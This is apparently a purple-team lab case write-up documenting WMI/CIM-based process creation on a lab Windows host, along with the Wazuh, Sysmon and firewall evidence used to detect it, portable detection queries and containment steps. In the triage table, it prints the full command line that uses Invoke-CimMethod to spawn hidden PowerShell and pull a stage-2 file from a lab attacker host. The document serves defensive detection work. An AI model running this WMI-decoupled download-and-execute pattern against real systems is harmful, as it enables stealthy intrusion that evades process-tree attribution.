# AGC-016 — WMI-Based Local Process Creation (`Win32_Process.Create`, `WmiPrvSE.exe` Decoupling & CIM Stage-2 Pull)

<p align="center">
  <img alt="Category" src="https://img.shields.io/badge/Category-02--Execution-0F766E?style=for-the-badge&labelColor=0B1220">
  <img alt="MITRE" src="https://img.shields.io/badge/MITRE-T1047%20%C2%B7%20T1059.001%20%C2%B7%20T1059.003%20%C2%B7%20T1105-red?style=for-the-badge&labelColor=0B1220">
  <img alt="Verdict" src="https://img.shields.io/badge/Verdict-True%20Positive-critical?style=for-the-badge&labelColor=0B1220">
  <img alt="Confidence" src="https://img.shields.io/badge/Confidence-Critical-red?style=for-the-badge&labelColor=0B1220">
  <img alt="Methodology" src="https://img.shields.io/badge/Purple%20Team-Red%20%2B%20Blue%20Live-success?style=for-the-badge&labelColor=0B1220">
</p>

> **Role Attribution & Engineering Transparency:**  
> * **Live Red+Blue Execution, SIEM Triage & Incident Investigation:** Executed end-to-end by **Ali Hayder Fawzi (TOOSHY2)** acting as **SOC Tier-1 / Tier-2 Analyst**.  
> * **Tier-3 SIEM Infrastructure & Defensive Scripting Assistance:** The custom **Wazuh SOC Operations Dashboard** ([`docs/05-wazuh-soc-dashboard-and-rules.md`](../../../docs/05-wazuh-soc-dashboard-and-rules.md)), Tier-3 rules (`100116`, `100126`), and Blue Team automation helpers ([`Investigate-WMIExec.ps1`](tools/Investigate-WMIExec.ps1), [`Contain-AGC016.ps1`](tools/Contain-AGC016.ps1), and [`agc016-wmi-process-creation.yml`](detections/agc016-wmi-process-creation.yml)) were developed with **AI engineering assistance acting in a SOC Tier-3 / Detection Engineering role** under Ali's architectural direction, live testing, and review.

---

## 1. Executive Incident Brief & Case Metadata

| Case Attribute | Specification / Verified Value |
|:---|:---|
| **Incident ID** | `AGC-016` (`T100-016` — **Category `02-execution`, Case 6 of 8**) |
| **Primary Technique** | `T1047` (Windows Management Instrumentation — Local `Win32_Process.Create`) |
| **Supporting Techniques** | `T1059.001` (PowerShell) · `T1059.003` (Windows Command Shell) · `T1105` (Ingress Tool Transfer) · `T1071.001` (HTTP) |
| **Pyramid of Pain Level** | **Level 6 — TTPs (Tough!)** — Dual-side behavioral correlation defeating `WmiPrvSE.exe` parent-child process-tree decoupling |
| **Investigating Analyst** | **Ali Hayder Fawzi (TOOSHY2)** |
| **Execution Window** | `2026-12-13` — `13:34` to `13:57 UTC` |
| **Target Endpoint** | `COMPROMISED-HOST-01` / `COMPROMISED-01` (`10.10.10.103` — `ASHFORDGROVE\Administrator`, Windows 11 Pro `10.0.26200`, Wazuh Agent `004`) |
| **Adversary Host (Red)** | `EXT-ATTACKER-SIM` (`10.10.40.10:80` — hosting `/agc016-stage2.txt`) |
| **Perimeter Firewall** | `OPNsense-FW` (`10.10.10.1` — LAN `em1` rule `P14-RuleA`, `rulenr 121`, `id 21769`) |
| **SIEM & Custom Rules** | `WAZUH-SIEM-01` (`10.10.30.10`) — Custom **`100126` (Lvl 13 Caller Attribution)** + Built-in **`92070` (Lvl 6 WMI Child — Shadowing Audit)** |
| **Triage Verdict** | **True Positive (Confirmed Dual-Vector WMI/CIM Process Creation, `WmiPrvSE.exe` Decoupling & Remote Stage-2 Ingress)** |
| **Triage Confidence** | **Critical** (`100%` precision — `0` FP on benign `Get-CimInstance` control, exact 5-tuple match `srcport 58903` across Sysmon EID 3, OPNsense & Kali, plus `WMI-Activity EID 5857` `PID 9492` correlation) |
| **MITRE Navigator Layer** | [`AGC-016.json`](../../../MITRE-Mapping/layers/AGC-016.json) |
| **Kill-Chain Context** | ◀ [`AGC-015`](../AGC-015-signed-binary-proxy/README.md) (Signed Binary Proxy) · ▶ [`AGC-017`](../AGC-017-task-triggered-execution/README.md) (Task-Triggered Execution) · Lateral Bridge: [`AGC-046`](../../07-lateral-movement/AGC-046-remote-wmi-execution/README.md) |

### Executive Summary
Because Microsoft removed the legacy `wmic.exe` utility from Windows 11 24H2/25H2 (`10.0.26200`), modern adversaries invoke **`Win32_Process.Create`** through PowerShell's **`Invoke-WmiMethod`** (DCOM/WMI) and **`Invoke-CimMethod`** (modern CIM/WS-Man). Doing so forces the signed Windows provider host **`C:\Windows\System32\wbem\WmiPrvSE.exe`** to spawn the payload — **severing the normal parent-child process tree** between the attacker's shell and the executed child.

In Scenario **AGC-016**, we executed and investigated a full three-path Purple Team test against `COMPROMISED-HOST-01`:

1. **Benign Precision Control (`0 False Positives`):** Executed read-only `Get-CimInstance Win32_OperatingSystem` (`Microsoft Windows 11 Pro 10.0.26200`) — confirming **zero alerts** from our Tier-3 detection rules.
2. **Vector A — Classic WMI (`Invoke-WmiMethod` ➔ `WmiPrvSE.exe` ➔ `cmd.exe`):** Caller `powershell.exe` (`PID 600`, `13:41:30Z`) invoked `Win32_Process.Create`, returning `ReturnValue: 0` and spawning decoupled child **`cmd.exe` (`PID 9572`, `13:41:31Z`)** under **`WmiPrvSE.exe` (`PID 9492`)** to write `AGC-016-wmi-cmd-verified` into `C:\Windows\Temp\agc016.txt`.
3. **Vector B — Modern CIM (`Invoke-CimMethod` ➔ `WmiPrvSE.exe` ➔ Hidden `powershell.exe` ➔ Kali Stage-2):** Caller `powershell.exe` (`PID 8832`, `13:41:35Z`, Wazuh Doc `mD6Zb6IBQNVPGHOHJs5I`) invoked `Invoke-CimMethod -ClassName Win32_Process -MethodName Create`, spawning decoupled **`powershell.exe -WindowStyle Hidden` (`PID 8932`, `13:41:37Z`)** under the same **`WmiPrvSE.exe` (`PID 9492`)**. `PID 8932` opened TCP **`10.10.10.103:58903 ➔ 10.10.40.10:80`** across **OPNsense (`P14-RuleA`, `id 21769`)**, downloaded `/agc016-stage2.txt` from Kali (`WindowsPowerShell/5.1.26100.9818`), and appended `AGC-016-wmi-cim-stage2-verified`.
4. **Four-Source Forensic Attribution & Rule-Shadowing Discovery:**
   - **Wazuh Tier-3 Caller Rule `100126` (Level 13)** fired immediately on both `PID 600` and `PID 8832` (`T1047, T1059.001`), restoring caller attribution across the decoupled `WmiPrvSE.exe` boundary.
   - **Live Detection-Engineering Discovery:** Auditing `/var/ossec/logs/alerts/alerts.json` revealed that built-in Wazuh rule **`92070` (Level 6)** matched `WmiPrvSE.exe (PID 9492) -> powershell.exe (PID 8932)` and **shadowed** custom child rule `100116` (Level 11), keeping `92070` below the Tier-1 dashboard threshold (`level >= 7`). Dual-layer caller rule **`100126` (Level 13)** prevented any SIEM blind spot, and we document the exact `<if_sid>92070, 61603</if_sid>` rule-chaining fix in Section 4.
   - **`Investigate-WMIExec.ps1`** correlated **Sysmon EID 1** (`PID 9492 -> 9572 & 8932`), **WMI-Activity/Operational EID 5857** (`CIMWin32` loaded in `wmiprvse.exe; ProcessID = 9492` at `13:41:30Z`), **Sysmon EID 3** (`PID 8932`, `srcport 58903`), and audited live lateral-movement exposure (`RPC/DCOM TCP 135: Listening`, `WinRM: Running`, `WMI Inbound Firewall: 0 rules enabled`).
   - **`Contain-AGC016.ps1`** confirmed `0` lingering `WmiPrvSE.exe` child shells and `0` fileless **WMI Permanent Event Subscriptions** (`root\subscription`), then quarantined `C:\Windows\Temp\agc016.txt` with SHA-256 chain of custody.

---

## 2. Multi-Vector WMI/CIM Matrix & Decoupled Process-Tree Correlation Graph

### Three-Vector WMI/CIM Test Matrix

| Test Vector | Invocation Method (`UTC`) | Caller PID ➔ `WmiPrvSE` PID ➔ Child PID | Network / File Outcome | SIEM & Telemetry Proof |
|:---|:---|:---|:---|:---|
| **0. Control (`0 FP`)** | `Get-CimInstance Win32_OperatingSystem` | Read-only WMI query (no child spawned) | Returned `Windows 11 Pro 10.0.26200` | **None (`0 FP`)** — Verified Precision |
| **A. Classic WMI** | `Invoke-WmiMethod -Class Win32_Process -Name Create` (`13:41:30Z`) | `PS 600` ⤏ **`WmiPrvSE 9492`** ➔ **`cmd.exe 9572`** (`13:41:31Z`) | Wrote `AGC-016-wmi-cmd-verified` to `C:\Windows\Temp\agc016.txt` | **Wazuh `100126` (Lvl 13)** + Sysmon EID 1 + **WMI EID 5857 (`PID 9492`)** |
| **B. Modern CIM + Stage-2** | `Invoke-CimMethod -ClassName Win32_Process -MethodName Create` (`13:41:35Z`) | `PS 8832` ⤏ **`WmiPrvSE 9492`** ➔ **`powershell.exe -WindowStyle Hidden 8932`** (`13:41:37Z`) | Egress **`:58903 ➔ 10.10.40.10:80`** · Appended `AGC-016-wmi-cim-stage2-verified` | **Wazuh `100126` (Lvl 13)** + Built-in **`92070` (Lvl 6)** + Sysmon EID 1/3 + **OPNsense `id 21769`** + Kali `http.log` |

### End-to-End WMI Decoupling Reconstruction & 5-Tuple Network Correlation Graph

```mermaid
flowchart TB
    PS0["Interactive Admin Shell<br/>powershell.exe · PID 2232<br/>ASHFORDGROVE\Administrator"]
    CA["Vector A Caller · PID 600 (13:41:30Z)<br/>Invoke-WmiMethod Win32_Process.Create<br/>Wazuh Rule 100126 (Lvl 13)"]
    CB["Vector B Caller · PID 8832 (13:41:35Z)<br/>Invoke-CimMethod Win32_Process.Create<br/>Wazuh Rule 100126 (Lvl 13 · Doc mD6Zb6...)"]
    WMI["WmiPrvSE.exe · PID 9492 (Signed OS Host)<br/>WMI-Activity EID 5857 (13:41:30Z)<br/>Loaded cimwin32.dll (Result 0x0)"]
    CH1["Decoupled Child A · cmd.exe (PID 9572)<br/>13:41:31Z · echo AGC-016-wmi-cmd-verified<br/>ParentImage = WmiPrvSE.exe"]
    CH2["Decoupled Child B · powershell.exe (PID 8932)<br/>13:41:37Z · -WindowStyle Hidden Stage-2 Pull<br/>Wazuh Built-in 92070 (Lvl 6)"]
    FW["OPNsense-FW · 10.10.10.1 (13:41:38)<br/>em1 IN PASS · 10.10.10.103:58903 -> 10.10.40.10:80<br/>P14-RuleA (id 21769 · rulenr 121)"]
    KALI["EXT-ATTACKER-SIM · 10.10.40.10:80<br/>13:41:38Z · GET /agc016-stage2.txt<br/>UA: WindowsPowerShell/5.1.26100.9818"]

    PS0 --> CA
    PS0 --> CB
    CA -. "COM / RPC Boundary<br/>(Tree Decoupled!)" .-> WMI
    CB -. "CIM / WMI Boundary<br/>(Tree Decoupled!)" .-> WMI
    WMI -->|"Sysmon EID 1"| CH1
    WMI -->|"Sysmon EID 1"| CH2
    CH2 -->|"Sysmon EID 3 :58903"| FW
    FW -->|"TCP/80"| KALI

    classDef parent fill:#0B1F2A,stroke:#2DD4BF,color:#CCFBF1
    classDef crit fill:#3B0D18,stroke:#F43F5E,color:#FFE4E6
    classDef wmi fill:#1E1B4B,stroke:#818CF8,color:#E0E7FF
    classDef net fill:#2A1D0B,stroke:#F59E0B,color:#FEF3C7
    class PS0 parent
    class CA,CB,CH1,CH2 crit
    class WMI wmi
    class FW,KALI net
```

---

## 3. Hands-On Execution & Forensic Evidence (10 Live Captures)

### Step 1: Adversary Stage-2 Payload Verified (`EXT-ATTACKER-SIM`)
On `EXT-ATTACKER-SIM` (`10.10.40.10`), `/opt/attacker/www/agc016-stage2.txt` (`SHA-256: d1740f79eb40cbe348a69cca35338972c3a682e30d364082b05dda47a3a8fee5`) was verified live over `attacker-http.service` (`active`):

![Kali Stage-2 Payload Readiness for AGC-016](screenshots/AGC-016-1.png)
*Figure 1: `EXT-ATTACKER-SIM` (`10.10.40.10`) verifying `/agc016-stage2.txt` (`AGC-016-wmi-cim-stage2-verified`) and `attacker-http.service` status `active`.*

---

### Step 2: Three-Vector WMI/CIM Execution & Kali HTTP Egress Proof
On `COMPROMISED-HOST-01`, the read-only `Get-CimInstance Win32_OperatingSystem` precision control ran first, followed by Vector A (`Invoke-WmiMethod`, returning `ProcessId: 9572`, `ReturnValue: 0`) and Vector B (`Invoke-CimMethod`, returning `ProcessId: 8932`, `ReturnValue: 0`). Reading `C:\Windows\Temp\agc016.txt` verified both decoupled payloads executed cleanly:

![Three-Vector WMI and CIM Execution on Victim Host](screenshots/AGC-016-2.png)
*Figure 2: Elevated PowerShell on `COMPROMISED-HOST-01` executing the benign `Get-CimInstance` control (`Microsoft Windows 11 Pro 10.0.26200`), Vector A (`ProcessId: 9572`, `ReturnValue: 0`), and Vector B (`ProcessId: 8932`, `ReturnValue: 0`), confirming both output strings in `C:\Windows\Temp\agc016.txt`.*

On `EXT-ATTACKER-SIM`, `/opt/attacker/logs/http.log` confirmed the decoupled hidden PowerShell child (`PID 8932`) pulled `/agc016-stage2.txt` at `13:41:38Z` bearing `WindowsPowerShell/5.1.26100.9818`:

![Kali HTTP Sink Log Showing WMI CIM Stage-2 Pull](screenshots/AGC-016-3.png)
*Figure 3: `EXT-ATTACKER-SIM` (`tail -n 10 /opt/attacker/logs/http.log`) logging `2026-12-13T13:41:38Z GET http src=10.10.10.103 path=/agc016-stage2.txt host=10.10.40.10 ua=Mozilla/5.0 ... WindowsPowerShell/5.1.26100.9818`.*

---

### Step 3: Live Wazuh Tier-1 Dashboard Surge (Rule `100126` Caller Attribution)
Refreshing **Ashford Grove SOC — Tier-1 Execution & Alert Triage Operations** (`Last 15 minutes`, `13:43`) surfaced **`2` Actionable / High-Critical / Custom AGC / Execution Alerts** isolated to `COMPROMISED-01` — both fired by **Tier-3 Caller Attribution Rule `100126` (Level 13)** for `PID 600` (`Invoke-WmiMethod`) and `PID 8832` (`Invoke-CimMethod`), mapped to **`T1047`** & **`T1059.001`** with **`0` false positives** on the read-only `Get-CimInstance` control:

![Wazuh Tier-1 Operations Dashboard Showing Rule 100126](screenshots/AGC-016-4.png)
*Figure 4: Wazuh Tier-1 Operations Dashboard (`Last 15 minutes`) displaying `2` Actionable / Critical alerts from Rule `100126` (Level 13), MITRE ATT&CK donut (`T1047`, `T1059.001`), and `100%` endpoint isolation to `COMPROMISED-01`.*

---

### Step 4: Deep-Dive SIEM Triage — Tier-3 Rule `100126` (Level 13 CIM Caller Attribution)
Inspecting Wazuh Discover document **`mD6Zb6IBQNVPGHOHJs5I`** (`wazuh-alerts-4.x-2026.12.13`, Alert ID `1797168635.6818466`) captured the complete `Invoke-CimMethod` caller telemetry needed to bridge the broken `WmiPrvSE.exe` parent chain:

| Wazuh / Sysmon Field | Verified Forensic Value |
|:---|:---|
| **Document ID / Alert ID** | `mD6Zb6IBQNVPGHOHJs5I` · `1797168635.6818466` (`wazuh-alerts-4.x-2026.12.13`) |
| **Rule ID / Severity** | **`100126`** · **Level `13` (Critical)** · `firedtimes: 8` |
| **MITRE Mapping** | **`T1047`** (`Windows Management Instrumentation`), **`T1059.001`** (`PowerShell`) — `Execution` |
| **Endpoint / Agent** | `COMPROMISED-01` (`agent.id: 004`, `agent.ip: 10.10.10.103`) |
| **Caller Process** | `powershell.exe` (`PID: 8832`, `ProcessGuid: {eb65e329-a08d-6b1e-db04-000000002b00}`, `ParentPID: 2232`) |
| **Binary Hash (SHA-256)** | `D8F182560210D43BAAF767D482AD1DC1207372522E91413B9D5E515A875E552D` (`Windows PowerShell 5.1`, `10.0.26100.9818`) |
| **CommandLine** | `Invoke-CimMethod -ClassName Win32_Process -MethodName Create -Arguments @{ CommandLine = 'powershell.exe -NoProfile -WindowStyle Hidden -Command (Invoke-WebRequest -Uri http://10.10.40.10/agc016-stage2.txt -UseBasicParsing).Content.Trim() \| Add-Content C:\Windows\Temp\agc016.txt' }` |
| **User / Event UTC** | `ASHFORDGROVE\Administrator` (`IntegrityLevel: High`) · `2026-12-13 13:41:33.302 UTC` (`EventRecordID: 52989`) |

![Wazuh Discover Sysmon Fields for Rule 100126](screenshots/AGC-016-5.png)
*Figure 5: Upper section of Wazuh Discover document `mD6Zb6IBQNVPGHOHJs5I` showing `agent.id: 004` (`COMPROMISED-01`), `PID 8832`, `ProcessGuid`, and the full `Invoke-CimMethod` Stage-2 command line.*

![Wazuh Discover Rule 100126 Level 13 Metadata](screenshots/AGC-016-6.png)
*Figure 6: Lower section of Discover document `mD6Zb6IBQNVPGHOHJs5I` confirming `rule.id: 100126`, `rule.level: 13`, `threadID: 4584`, `EventRecordID: 52989`, and automatic MITRE tags (`T1047, T1059.001`).*

---

### Step 5: Exact 5-Tuple Perimeter Firewall Correlation (`OPNsense-FW`)
Filtering **OPNsense ➔ Firewall: Log Files: Live View** (`10.10.10.1`) for `10.10.40.10` + `pass` matched the **exact ephemeral TCP source port `58903`** recorded by Sysmon EID 3 for the WMI-spawned hidden PowerShell child (`PID 8932`):

- **Timestamp:** `2026-12-13T13:41:38` | **Action:** `pass` (`dir: in`, `interface: em1`, `id: 21769`)
- **5-Tuple:** `TCP 10.10.10.103:58903 ➔ 10.10.40.10:80` (`proto: tcp/6`, `seq: 1705890935`)
- **Firewall Policy:** `P14-RuleA: COMPROMISED-01 -> EXT-ATTACKER-SIM tcp/80 (phishing/C2 HTTP)` (`rulenr: 121`, `rid: 058eec2141611cad425560edfdfa2920`)

![OPNsense Live View Detailed Rule Info Modal for srcport 58903](screenshots/AGC-016-7.png)
*Figure 7: OPNsense Live View Detailed Rule Info modal proving `action: pass`, `dir: in`, `src: 10.10.10.103`, `srcport: 58903`, `dst: 10.10.40.10:80`, and `label: P14-RuleA` at `2026-12-13T13:41:38`.*

---

### Step 6: Automated WMI Forensics (`WmiPrvSE` + `EID 5857` + `EID 3` + Lateral Exposure Audit)
Executing **[`Investigate-WMIExec.ps1`](tools/Investigate-WMIExec.ps1)** (`13:54:46 UTC`) correlated all four telemetry pillars in a single pass and exported `C:\SOC-Tools\AGC-016\agc016-forensic-timeline.json`:

1. **`[1/5]` Decoupled Children & Callers (Sysmon EID 1):** Matched **`WmiPrvSE.exe (PID 9492) ➔ cmd.exe (PID 9572)`** (`13:41:31Z`) to caller **`PID 600`** (`13:41:30Z`), and **`WmiPrvSE.exe (PID 9492) ➔ powershell.exe (PID 8932)`** (`13:41:37Z`) to caller **`PID 8832`** (`13:41:35Z`).
2. **`[2/5]` WMI Provider Load (`WMI-Activity/Operational EID 5857`):** Confirmed **`CIMWin32 provider started with result code 0x0. HostProcess = wmiprvse.exe; ProcessID = 9492; ProviderPath = %systemroot%\system32\wbem\cimwin32.dll`** at **`13:41:30Z`** — the exact second and exact `WmiPrvSE.exe` PID (`9492`) that spawned both children!
3. **`[3/5]` WMI Child Network Egress (Sysmon EID 3):** Confirmed `PID 8932` opened **`10.10.10.103:58903 ➔ 10.10.40.10:80`** (`13:41:39Z`), closing the 5-tuple loop with OPNsense and Kali.
4. **`[4/5]` & `[5/5]` Persistence Check & Lateral Movement Exposure Audit:** Confirmed `0` `CommandLineEventConsumer` entries, while exposing a realistic posture finding ahead of `AGC-046` (`Remote WMI Execution`): **`RPC/DCOM Port 135 Listening: True`** and **`WinRM Service Status: Running`**, mitigated at the host firewall layer by **`Firewall WMI Inbound Rules On: 0 rules enabled`**.

![Investigate-WMIExec Part 1 — WMI Children and Callers](screenshots/AGC-016-8.png)
*Figure 8: `Investigate-WMIExec.ps1` (`[1/5]`) reconstructing both decoupled `WmiPrvSE.exe (PID 9492)` children (`cmd.exe PID 9572` and `powershell.exe PID 8932`) alongside their exact caller PIDs (`600` and `8832`).*

![Investigate-WMIExec Part 2 — EID 5857, EID 3 Egress, and Lateral Exposure Audit](screenshots/AGC-016-9.png)
*Figure 9: `Investigate-WMIExec.ps1` (`[2/5]`–`[5/5]`) proving `WMI EID 5857` (`CIMWin32` in `wmiprvse.exe PID 9492` at `13:41:30Z`), Sysmon EID 3 `PID 8932` (`:58903 -> 10.10.40.10:80`), `0` WMI persistence consumers, and live DCOM/WinRM exposure audit.*

---

### Step 7: Active Containment, WMI Permanent Subscription Sweep & SHA-256 Quarantine
Executing **[`Contain-AGC016.ps1`](tools/Contain-AGC016.ps1)** (`13:56:29 UTC`) verified `0` lingering `WmiPrvSE.exe` child shells, swept `root\subscription` (`0` non-default `__EventFilters`, `0` `CommandLineEventConsumers`, `0` `__FilterToConsumerBinding` — ruling out `T1546.003` fileless WMI persistence), and quarantined `C:\Windows\Temp\agc016.txt` with SHA-256 chain of custody:

![Contain-AGC016 WMI Persistence Sweep and SHA-256 Quarantine](screenshots/AGC-016-10.png)
*Figure 10: `Contain-AGC016.ps1` (`13:56:29 UTC`) confirming `0` lingering WMI shells, `0` non-default WMI permanent subscriptions, SHA-256 quarantine of `agc016.txt` (`B42486FE...3F9D80134`), `Original Temp path clean: True`, and production hardening commands.*

---

## 4. Tier-3 Detection Engineering Finding: Wazuh Rule-Shadowing Audit (`92070` vs `100116`)

Auditing `/var/ossec/logs/alerts/alerts.json` on `WAZUH-SIEM-01` after live execution uncovered an authentic **Wazuh rule-tree shadowing behavior** that every Detection Engineer encounters in production:

| Telemetry Event (`COMPROMISED-01`) | Matched Wazuh Rule | Level | Visible on Tier-1 Dashboard (`Lvl >= 7`)? | Engineering Analysis |
|:---|:---|:---:|:---:|:---|
| `powershell.exe (PID 600)` invoking `Invoke-WmiMethod` | **Custom `100126`** | **13** | **Yes** | Caught caller immediately (`T1047, T1059.001`). |
| `powershell.exe (PID 8832)` invoking `Invoke-CimMethod` | **Custom `100126`** | **13** | **Yes** | Caught modern CIM caller immediately (`T1047, T1059.001`). |
| `WmiPrvSE.exe (PID 9492) ➔ powershell.exe (PID 8932)` | **Built-in `92070`** | **6** | **No (Shadowed!)** | Built-in `0800-sysmon_id_1.xml` child rule **`92070`** (`Windows management instrumentation (WMI) created a powershell process`) matched inside `sysmon_eid1_detections` at **Level 6**, preempting custom `100116` (`<if_group>sysmon_event1</if_group>`)! |

**Production Rule-Chaining Fix (Why Dual-Layer Detection Matters):**
- Because we built **Rule `100126` (Caller Attribution)** in addition to `100116`, the SOC retained **100% visibility at Level 13** on the Tier-1 dashboard despite built-in rule `92070` shadowing `100116`.
- To also promote `WmiPrvSE.exe` child alerts (e.g., for **remote DCOM/WMI lateral movement in `AGC-046`**, where the caller lives on a *different* host!), production Wazuh tuning attaches `100116` directly beneath built-in WMI child SIDs (`<if_sid>92070, 61603</if_sid>`).

---

## 5. Multi-SIEM Portable Detection Engineering

### 5.1 Portable Sigma Rule (YAML)
Stored at [`detections/agc016-wmi-process-creation.yml`](detections/agc016-wmi-process-creation.yml) — covers both `selection_wmiprvse_child` (`ParentImage: \WmiPrvSE.exe` ➔ `cmd`/`powershell`/`mshta`) and `selection_wmi_caller` (`Invoke-WmiMethod`, `Invoke-CimMethod`, `Win32_Process.*Create`, `process call create`).

### 5.2 Splunk SPL (`index=sysmon EventCode=1`)
```spl
index=sysmon EventCode=1
| where (match(lower(ParentImage), "\\\\wmiprvse\\.exe$")
         AND match(lower(Image), "\\\\(cmd|powershell|pwsh|mshta|wscript|cscript)\\.exe$"))
     OR match(CommandLine, "(?i)(Win32_Process.*Create|Invoke-(Wmi|Cim)Method.*Win32_Process|process\\s+call\\s+create)")
| table _time host User ParentImage ParentProcessId Image ProcessId CommandLine
| sort - _time
```

### 5.3 Microsoft Sentinel / Defender for Endpoint (KQL)
```kql
DeviceProcessEvents
| where Timestamp > ago(24h)
| where (InitiatingProcessFileName =~ "wmiprvse.exe"
         and FileName in~ ("cmd.exe","powershell.exe","pwsh.exe","mshta.exe","wscript.exe","cscript.exe"))
     or ProcessCommandLine matches regex @"(?i)(Win32_Process.*Create|Invoke-(Wmi|Cim)Method.*Win32_Process|process\s+call\s+create)"
| project Timestamp, DeviceName, AccountName, InitiatingProcessFileName, FileName, ProcessCommandLine
| order by Timestamp desc
```

---

## 6. NIST SP 800-61r2 Incident Response & Enterprise Hardening

```
            PHASE 1: DETECTION & ANALYSIS (T0 - 5m)
                               |
     +-------------------------+-------------------------+
     |                                                   |
Dual-Layer WMI Triage                            4-Source Correlation
- Triage Rule 100126 (Lvl 13) for                - Run Investigate-WMIExec.ps1.
  Invoke-WmiMethod / Invoke-CimMethod.           - Match WMI EID 5857 (PID 9492)
- Audit built-in Rule 92070 (Lvl 6).               + Sysmon EID 3 (:58903) -> FW.
     |                                                   |
     +-------------------------+-------------------------+
                               |
            PHASE 2: CONTAINMENT & ERADICATION (T5m - 15m)
                               |
     +-------------------------+-------------------------+
     |                                                   |
Active WMI & Persistence Sweep                   Network & Artifact Eradication
- Run Contain-AGC016.ps1:                        - Block 10.10.40.10:80 at OPNsense.
  * Verify 0 active WmiPrvSE shells.             - Hunt domain WmiPrvSE children for
  * Sweep root\subscription (0 entries).           remote DCOM/WinRM lateral pivot.
  * Quarantine agc016.txt w/ SHA-256.
     |                                                   |
     +-------------------------+-------------------------+
                               |
            PHASE 3: RECOVERY & PREVENTION HARDENING
                               |
     +-------------------------+-------------------------+
     |                                                   |
Wazuh Rule-Chaining Upgrade                      Workstation Lateral Hardening
- Promote built-in Rule 92070 via                - Keep WMI-In firewall group disabled
  <if_sid>92070, 61603</if_sid> in                 on workstations (TCP 135/DCOM).
  Rule 100116 for remote WMI (AGC-046).          - Restrict root\cimv2 ACLs & WinRM.
```

> **Lab Continuity Note:** Containment swept WMI subscriptions and quarantined `C:\Windows\Temp\agc016.txt` without disabling local WMI or WinRM services so upcoming `AGC-017`, `AGC-022` (WMI Event Subscription Persistence), and `AGC-046` (Remote WMI Lateral Movement) remain unobstructed.

---

## 7. SOC L1 ➔ Tier 2 Escalation Ticket

```ini
[TICKET HANDOVER: TIER 1 -> TIER 2]
Ticket ID       : INC-AGC-016
Severity / Pri  : CRITICAL (P1 - WMI/CIM Process Creation)
Triage Verdict  : True Positive (T1047 + T1059.001/.003)
Assigned Analyst: Ali (TOOSHY2) | Shift UTC: 2026-12-13
Affected Host   : COMPROMISED-01 (10.10.10.103) \ Administrator
Adversary Infra : EXT-ATTACKER-SIM (10.10.40.10:80)

[INCIDENT SUMMARY]
Both classic Invoke-WmiMethod (PID 600) and modern CIM
Invoke-CimMethod (PID 8832) invoked Win32_Process.Create on
COMPROMISED-01, spawning decoupled cmd.exe (PID 9572) and
hidden powershell.exe (PID 8932) under WmiPrvSE.exe (9492).
PID 8932 fetched Stage-2 (/agc016-stage2.txt) from Kali.

[TRIAGE & FORENSIC EVIDENCE]
• Wazuh Alerts  : Rule 100126 (Lvl 13) x2; built-in 92070.
• Precision Test: Get-CimInstance read query gave 0 FP hits.
• WMI EID 5857  : CIMWin32 loaded in WmiPrvSE PID 9492.
• 5-Tuple Proof : PID 8932 :58903 -> OPNsense -> Kali log.
• Persistence   : 0 WMI EventFilters / Consumers / Bindings.
• Containment   : agc016.txt quarantined (SHA-256 verified).

[ACTION ITEMS FOR TIER 2]
[ ] Block 10.10.40.10:80 at OPNsense perimeter firewall.
[ ] Hunt domain hosts for remote WmiPrvSE.exe child shells.
[ ] Audit WinRM (Running) & DCOM TCP/135 lateral posture.
[ ] Chain Rule 100116 to <if_sid>92070</if_sid> in Wazuh.
[ ] Restrict root\cimv2 namespace permissions via wmimgmt.
```

---

## 8. MITRE ATT&CK Mapping

| Tactic | Technique ID | Technique Name | Verified Evidence & Observation | Verdict / Confidence |
|:---|:---|:---|:---|:---|
| **Execution (`TA0002`)** | `T1047` | Windows Management Instrumentation | `Invoke-WmiMethod` (`PID 600`) & `Invoke-CimMethod` (`PID 8832`, Doc `mD6Zb6IBQNVPGHOHJs5I`) invoked `Win32_Process.Create`; `WmiPrvSE.exe` (`PID 9492`, confirmed via `WMI-Activity EID 5857` `CIMWin32`) spawned `cmd.exe` (`PID 9572`) and hidden `powershell.exe` (`PID 8932`). | **True Positive / Critical** |
| **Execution (`TA0002`)** | `T1059.001` | PowerShell | Caller shells (`PID 600`, `PID 8832`) fired Wazuh `100126` (Lvl 13); WMI-spawned `powershell.exe -WindowStyle Hidden` (`PID 8932`) pulled Stage-2 from Kali (`WindowsPowerShell/5.1.26100.9818`). | **True Positive / Critical** |
| **Execution (`TA0002`)** | `T1059.003` | Windows Command Shell | Decoupled `cmd.exe` (`PID 9572`) spawned under `WmiPrvSE.exe` (`PID 9492`) at `13:41:31Z` wrote `AGC-016-wmi-cmd-verified` to `C:\Windows\Temp\agc016.txt`. | **True Positive / Critical** |
| **Command & Control (`TA0011`)** | `T1105` | Ingress Tool Transfer | WMI-spawned hidden PowerShell (`PID 8932`) downloaded `http://10.10.40.10/agc016-stage2.txt` (`SHA-256: d1740f79...a8fee5`). | **True Positive / Critical** |
| **Command & Control (`TA0011`)** | `T1071.001` | Application Layer: Web Protocols | Exact 5-tuple `TCP 10.10.10.103:58903 ➔ 10.10.40.10:80` correlated across Sysmon EID 3, OPNsense `P14-RuleA` (`id 21769`), and Kali `http.log` (`13:41:38Z`). | **True Positive / High** |

---

## 9. Artifact & SHA-256 Chain of Custody

| Artifact / Binary | Path / Quarantine Location | SHA-256 Digest / Purpose |
|:---|:---|:---|
| `agc016.txt` (Quarantined) | `C:\SOC-Quarantine\AGC-016\agc016.txt.quarantined` (`60` bytes) | `B42486FED24C2CAFBFC4BF4BEC1E930F4633CBBD5CEAD19410F57EE3F9D80134` |
| `agc016-stage2.txt` (Kali Red Payload) | `EXT-ATTACKER-SIM:/opt/attacker/www/agc016-stage2.txt` | `D1740F79EB40CBE348A69CCA35338972C3A682E30D364082B05DDA47A3A8FEE5` |
| `powershell.exe` (Caller Binary) | `C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe` | `D8F182560210D43BAAF767D482AD1DC1207372522E91413B9D5E515A875E552D` |
| `agc016-forensic-timeline.json` | `COMPROMISED-01:C:\SOC-Tools\AGC-016\` (`11,154` bytes) | Structured JSON timeline (`WmiChildren`, `WmiCallers`, `EID 5857`, `EID 3`, `ExposureAudit`) |
| `quarantine-manifest.json` | `COMPROMISED-01:C:\SOC-Quarantine\AGC-016\` | SHA-256 chain-of-custody manifest (`2026-12-13T13:56:29Z`) |
| [`Investigate-WMIExec.ps1`](tools/Investigate-WMIExec.ps1) | `COMPROMISED-01:C:\SOC-Tools\AGC-016\` & Repo `tools/` | Blue Team WMI/CIM child+caller reconstructor, EID 5857 correlator & DCOM/WinRM exposure auditor |
